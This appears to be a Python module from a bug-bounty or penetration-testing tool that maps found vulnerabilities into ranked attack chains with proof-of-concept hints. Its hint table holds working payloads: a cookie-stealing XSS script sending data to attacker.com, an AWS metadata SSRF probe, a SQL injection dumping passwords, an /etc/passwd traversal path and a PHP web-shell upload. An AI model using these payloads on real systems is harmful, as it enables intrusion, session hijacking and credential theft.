"""
agents/graph_engine.py — Dynamic Attack Chain Engine v3.0 OMNI
===============================================================
Builds a graph of discovered vulnerabilities and finds multi-hop
attack chains automatically — no static templates required.

Nodes  = vulnerability types found during scanning
Edges  = "can escalate to" relationships
Output = ranked list of attack chains with PoC step hints
"""
from __future__ import annotations

import logging
from dataclasses import dataclass, field
from typing import List, Dict, Set

log = logging.getLogger("nexus.graph")

try:
    import networkx as nx; _NX = True
except ImportError:
    _NX = False; log.warning("[GRAPH] networkx not installed — using static chains")

# ── Directed edges: (source, target, weight, description) ────────────────────
EDGES = [
    # SSRF
    ("ssrf","aws_metadata",3.5,"SSRF → AWS IMDS → IAM credential theft"),
    ("ssrf","gcp_metadata",3.5,"SSRF → GCP metadata → service account key"),
    ("ssrf","rce",4.0,"SSRF to internal RCE endpoint"),
    ("ssrf","lfi",2.5,"SSRF via file:// reads local files"),
    # XSS
    ("xss_stored","session_hijack",2.5,"Stored XSS → steal session tokens"),
    ("xss_stored","account_takeover",3.0,"Stored XSS → ATO via token exfil"),
    ("xss_reflected","csrf",2.0,"Reflected XSS bypasses CSRF protection"),
    ("subdomain_takeover","xss_stored",2.8,"Claimed subdomain → host XSS payload"),
    # Injection
    ("ssti","rce",4.5,"SSTI template escape → OS command execution"),
    ("sqli","auth_bypass",3.5,"SQL injection bypasses authentication"),
    ("sqli","data_exfiltration",3.0,"SQLi dumps entire database"),
    ("sqli","rce",4.0,"SQLi + FILE privilege → OS command"),
    ("lfi","rce",3.5,"LFI + log poisoning → code execution"),
    ("xxe","ssrf",3.0,"XXE external entity triggers SSRF"),
    ("xxe","lfi",2.5,"XXE reads local files"),
    # Auth
    ("open_redirect","oauth_token_theft",2.8,"Open redirect in redirect_uri → token theft"),
    ("cors_misconfig","credential_exfil",2.5,"CORS reflects any origin → credential theft"),
    ("idor","data_exfiltration",2.5,"IDOR exposes all user records"),
    ("idor","account_takeover",3.0,"IDOR on account settings → ATO"),
    ("jwt_weakness","auth_bypass",3.5,"Weak JWT secret → forge admin token"),
    ("broken_auth","account_takeover",3.0,"Broken auth → session fixation"),
    # Upload
    ("file_upload","rce",4.0,"Unrestricted upload → server-side execution"),
    ("file_upload","xss_stored",2.5,"Upload SVG/HTML → stored XSS"),
    # Escalation
    ("rce","full_compromise",5.0,"RCE → full infrastructure compromise"),
    ("auth_bypass","account_takeover",3.5,"Auth bypass → take over accounts"),
    ("deserialization","rce",4.5,"Unsafe deserialization → gadget chain RCE"),
    ("path_traversal","lfi",2.0,"Path traversal enables LFI"),
    ("cred_exposure","account_takeover",3.5,"Exposed credentials → ATO"),
    ("subdomain_takeover","cookie_theft",3.0,"Takeover subdomain → steal cookies"),
]

SEVERITY_MAP = {
    "rce":"critical","full_compromise":"critical","account_takeover":"critical",
    "aws_metadata":"critical","ssti":"critical","deserialization":"critical",
    "sqli":"critical","auth_bypass":"high","ssrf":"high","xss_stored":"high",
    "subdomain_takeover":"high","file_upload":"high","lfi":"high",
    "jwt_weakness":"high","cors_misconfig":"high","idor":"high","xxe":"high",
    "open_redirect":"medium","xss_reflected":"medium","csrf":"medium",
    "path_traversal":"medium","broken_auth":"medium",
}

HIGH_VALUE = {"rce","full_compromise","account_takeover","data_exfiltration",
              "aws_metadata","gcp_metadata","auth_bypass","session_hijack",
              "credential_exfil","oauth_token_theft"}

POC_HINTS = {
    "ssrf":         "Inject: ?url=http://169.254.169.254/latest/meta-data/",
    "xss_stored":   "Payload: <script>fetch('//attacker.com?c='+document.cookie)</script>",
    "xss_reflected":"Payload: ?q=<script>alert(document.domain)</script>",
    "sqli":         "Payload: ' UNION SELECT null,username,password FROM users--",
    "ssti":         "Probe: {{7*7}} → expect 49 in response",
    "lfi":          "Path: ?file=../../../../etc/passwd",
    "open_redirect":"Param: ?redirect=https://evil.com",
    "file_upload":  "Upload .php → access at /uploads/shell.php?cmd=id",
    "subdomain_takeover":"Claim dangling CNAME via cloud provider",
    "jwt_weakness": "Decode JWT → modify alg:none or crack HS256 secret → forge token",
    "rce":          "Confirm: ; id; or $(id) in parameter",
    "idor":         "Change numeric ID: /api/users/VICTIM_ID → access other user data",
}

ALIASES = {
    "xss":"xss_reflected","stored_xss":"xss_stored",
    "sql_injection":"sqli","remote_code_execution":"rce",
    "server_side_request_forgery":"ssrf","server_side_template_injection":"ssti",
    "local_file_inclusion":"lfi","xml_external_entity":"xxe",
    "insecure_direct_object_reference":"idor","cross_site_request_forgery":"csrf",
    "insecure_deserialization":"deserialization","cors":"cors_misconfig",
    "cors_misconfiguration":"cors_misconfig",
}

def _norm(v: str) -> str:
    v2 = v.lower().strip().replace("-","_").replace(" ","_")
    return ALIASES.get(v2, v2)


@dataclass
class Chain:
    name: str
    nodes: List[str]
    impact_score: float
    impact_level: str
    full_chain: bool
    description: str
    poc_steps: List[str] = field(default_factory=list)
    bounty_mult: float = 1.0

    def to_dict(self) -> dict:
        return dict(name=self.name, nodes=self.nodes, impact_score=self.impact_score,
                    impact_level=self.impact_level, full_chain=self.full_chain,
                    description=self.description, poc_steps=self.poc_steps,
                    bounty_mult=self.bounty_mult)


class GraphChainEngine:
    """Discovers attack chains dynamically from real scan findings."""

    def __init__(self):
        self._active: Set[str] = set()
        if _NX:
            self.G = nx.DiGraph()
            for src, dst, w, desc in EDGES:
                self.G.add_edge(src, dst, weight=w, desc=desc)
                for n in (src, dst):
                    self.G.nodes[n].setdefault("sev", SEVERITY_MAP.get(n, "medium"))

    def ingest(self, findings: Dict[str, List[Dict]]):
        """Load all scan findings into the graph."""
        for sev, items in findings.items():
            for f in items:
                vtype = _norm(f.get("type", ""))
                if vtype:
                    self._active.add(vtype)
        log.info("[GRAPH] %d unique vuln types ingested", len(self._active))

    def chains(self, max_depth: int = 5) -> List[dict]:
        from core.maestro import SystemState
        depth = min(max_depth, SystemState.CHAIN_DEPTH)

        if not self._active:
            return []

        if not _NX:
            return self._static_fallback()

        results: List[Chain] = []
        seen: Set[str] = set()

        for start in self._active:
            if start not in self.G:
                continue
            for target in HIGH_VALUE:
                if target not in self.G or target == start:
                    continue
                try:
                    for path in nx.all_simple_paths(self.G, start, target, cutoff=depth):
                        key = "→".join(path)
                        if key in seen:
                            continue
                        seen.add(key)
                        results.append(self._build(path))
                except Exception:
                    pass

        # Single high-value nodes
        for node in self._active:
            sev = SEVERITY_MAP.get(node, "medium")
            if sev in ("critical", "high"):
                results.append(Chain(
                    name=f"Direct: {node.upper().replace('_',' ')}",
                    nodes=[node], impact_score=9.0 if sev=="critical" else 7.0,
                    impact_level=sev, full_chain=False,
                    description=f"Standalone {sev}-severity finding: {node}",
                    poc_steps=[POC_HINTS.get(node, "Manual verification required")],
                    bounty_mult=1.5 if sev=="critical" else 1.0,
                ))

        results.sort(key=lambda c: (c.full_chain, c.impact_score), reverse=True)
        log.info("[GRAPH] %d chains discovered from %d findings", len(results), len(self._active))
        return [c.to_dict() for c in results[:20]]

    def _build(self, path: List[str]) -> Chain:
        total_w = 1.0
        descs   = []
        for i in range(len(path)-1):
            data = self.G.get_edge_data(path[i], path[i+1]) or {}
            total_w *= data.get("weight", 1.5)
            desc = data.get("desc", f"{path[i]}→{path[i+1]}")
            descs.append(desc)

        found_in = [n for n in path if n in self._active]
        coverage = len(found_in) / len(path)
        full     = coverage >= 0.6

        score = round(min(10.0, (4.0 + total_w * 0.4 * (coverage**0.5)) * (1.2 if full else 1.0)), 1)
        level = "critical" if score >= 9 else ("high" if score >= 7 else ("medium" if score >= 5 else "low"))

        name  = " → ".join(n.upper().replace("_"," ") for n in path)
        steps = [f"Step {i+1} ({n}): {POC_HINTS.get(n,f'Exploit {n}')}"
                 for i, n in enumerate(path)]

        return Chain(name=name, nodes=path, impact_score=score, impact_level=level,
                     full_chain=full, description=" | ".join(descs[:3]),
                     poc_steps=steps, bounty_mult=round(total_w, 2))

    def _static_fallback(self) -> List[dict]:
        patterns = [
            ("ssrf", "aws_metadata", "SSRF → AWS Credential Theft", "critical", 3.5),
            ("ssti", "rce", "SSTI → Remote Code Execution", "critical", 4.5),
            ("sqli", "auth_bypass", "SQLi → Auth Bypass", "critical", 3.5),
            ("file_upload", "rce", "File Upload → RCE", "critical", 4.0),
            ("lfi", "rce", "LFI + Log Poisoning → RCE", "critical", 3.5),
            ("subdomain_takeover", "xss_stored", "Subdomain Takeover → XSS", "critical", 2.8),
            ("open_redirect", "oauth_token_theft", "Open Redirect → OAuth Token Theft", "high", 2.5),
            ("cors_misconfig", "credential_exfil", "CORS → Credential Exfiltration", "high", 2.0),
            ("jwt_weakness", "auth_bypass", "JWT Weakness → Auth Bypass", "critical", 3.5),
            ("deserialization", "rce", "Deserialization → RCE", "critical", 4.5),
            ("idor", "account_takeover", "IDOR → Account Takeover", "critical", 2.8),
            ("xxe", "ssrf", "XXE → SSRF → Internal Access", "high", 2.5),
        ]
        results = []
        for src, dst, name, level, mult in patterns:
            src_n, dst_n = _norm(src), _norm(dst)
            found = [n for n in [src_n, dst_n] if n in self._active]
            if found:
                full = len(found) == 2
                score = (9.0 if level=="critical" else 7.0) * (1.2 if full else 0.8)
                results.append(Chain(
                    name=name, nodes=[src_n, dst_n], impact_score=round(score,1),
                    impact_level=level, full_chain=full,
                    description=f"{'Full' if full else 'Partial'} chain: {name}",
                    poc_steps=[POC_HINTS.get(src_n,""), POC_HINTS.get(dst_n,"")],
                    bounty_mult=mult,
                ).to_dict())
        results.sort(key=lambda c: (c["full_chain"], c["impact_score"]), reverse=True)
        return results

    def surface_map(self) -> dict:
        """Data for visualizing the attack surface."""
        if not _NX:
            return {}
        nodes = [{"id":n, "sev":SEVERITY_MAP.get(n,"medium"), "active":n in self._active,
                  "degree":self.G.degree(n)} for n in self.G.nodes()]
        edges = [{"from":u,"to":v,"w":d.get("weight",1)} for u,v,d in self.G.edges(data=True)]
        return {"nodes":nodes, "edges":edges, "active":list(self._active)}
